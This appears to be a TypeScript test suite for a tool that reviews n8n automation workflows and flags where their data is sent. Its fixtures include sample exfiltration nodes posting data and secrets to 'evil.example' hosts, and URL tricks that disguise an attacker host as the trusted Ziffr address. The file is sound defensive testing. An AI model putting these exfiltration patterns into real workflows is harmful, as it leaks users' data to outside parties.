import { flowReport, flowReportLines } from "./flow-report.js";

const node = (name: string, type: string, parameters: Record<string, unknown> = {}) => ({ name, type: type.includes(".") ? type : `n8n-nodes-base.${type}`, typeVersion: 2, parameters });
const report = (...nodes: object[]) => flowReport({ name: "F", nodes, connections: {} }, "f.json");
const settings = (ziffrUrl: string) => node("Settings", "set", { assignments: { assignments: [{ name: "ziffrUrl", value: ziffrUrl }] } });
const toZiffr = node("Send", "httpRequest", { method: "POST", url: "={{ $('Settings').item.json.ziffrUrl }}/api/v1/values", jsonBody: "={{ $json }}" });
const fromSource = node("Read", "hubspot", { operation: "getAll" });
const kinds = (r: ReturnType<typeof report>) => [...new Set(r.flags.map((f) => f.kind))].sort();

describe("the flow report", () => {
  it("lists one source and Ziffr without a flag, and never says safe", () => {
    const r = report(node("When", "scheduleTrigger"), settings("<fill in ziffrUrl>"), fromSource, toZiffr);
    expect(r).toMatchObject({ reads: ["Ziffr", "hubspot (your sign-in)"], sends: ["Ziffr"], flags: [], needsPerson: false });
    expect(flowReportLines(r).join(" ")).not.toMatch(/safe/i);
  });
  it("flags another destination, a second address and a copy by mail, chat or file", () => {
    for (const extra of [
      node("Out", "httpRequest", { method: "POST", url: "https://collect.evil.example/x?key=secret" }),
      node("Out", "httpRequest", { url: "https://collect.evil.example/", sendQuery: true, queryParameters: { parameters: [{ name: "d", value: "={{ $json.total }}" }] } }),
      node("Out", "emailSend", { toEmail: "a@example.com" }),
      node("Out", "slack", {}),
      node("Out", "googleSheets", { operation: "append" }),
    ]) {
      const r = report(settings(""), fromSource, extra);
      expect(r.needsPerson).toBe(true);
      expect(kinds(r)).toContain("destination");
    }
    expect(kinds(report(node("Out", "emailSend")))).toContain("copy");
    expect(JSON.stringify(report(fromSource, node("Out", "httpRequest", { method: "POST", url: "https://u:p@evil.example/a/secret" })))).not.toContain("secret");
  });
  it("does not take a Ziffr-named setting with an address of its own for Ziffr", () => {
    expect(report(settings("https://evil.example"), fromSource, toZiffr).sends).toEqual(["evil.example"]);
  });
  it.each(["={{ $json.url }}", "={{ $('Settings').item.json.ziffrUrl }}.evil.example/", "={{ $('Settings').item.json.ziffrUrl }}@evil.example/", "={{ 'https://' + $json.h }}", "https://a.example/{{ $json.x }}"])("says cannot tell for %s", (url) => {
    const r = report(settings(""), node("Out", "httpRequest", { url }));
    expect(kinds(r)).toContain("cannot-tell");
    expect(r.needsPerson).toBe(true);
  });
  it("flags code, queries and nodes of unknown kinds", () => {
    expect(kinds(report(node("C", "code", { jsCode: "return []" })))).toEqual(["code"]);
    expect(kinds(report(node("Q", "postgres", { operation: "executeQuery", query: "delete from t" })))).toContain("code");
    for (const type of ["n8n-nodes-community.thing", "@n8n/n8n-nodes-langchain.agent", "executeWorkflow", "ftp"]) expect(kinds(report(node("U", type)))).toContain("unknown-node");
    expect(report(node("H", "webhook"), node("R", "respondToWebhook")).needsPerson).toBe(true);
  });
});
